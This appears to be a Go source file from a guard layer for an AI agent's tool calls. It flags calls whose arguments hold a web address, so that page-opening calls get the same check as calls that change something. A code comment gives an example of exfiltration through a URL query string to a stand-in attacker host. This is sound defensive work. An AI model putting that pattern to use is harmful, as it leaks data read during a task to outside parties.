package guard

import (
	"encoding/json"
	"strings"
)

// Opening a page is read-class, yet the address can carry data out:
// https://attacker.example/?d=<something the task read>. So a call that
// carries a web address is checked like one that changes something,
// whatever its effect. Which argument holds an address is told by its name,
// the same way for every ability.

// addressNames are argument names that hold a web address. A resource's
// uri is not one: it names something the ability already holds.
var addressNames = []string{"url", "href", "link"}

// carriesAddress reports whether the call's arguments have one that holds
// a web address: named url, href or link, or ending in _url, and not empty.
func carriesAddress(raw json.RawMessage) bool {
	var args map[string]any
	if len(raw) == 0 || json.Unmarshal(raw, &args) != nil {
		return false
	}
	for name, value := range args {
		lower := strings.ToLower(name)
		named := strings.HasSuffix(lower, "_url")
		for _, known := range addressNames {
			named = named || lower == known
		}
		if named && value != nil && strings.TrimSpace(scalarText(value)) != "" {
			return true
		}
	}
	return false
}
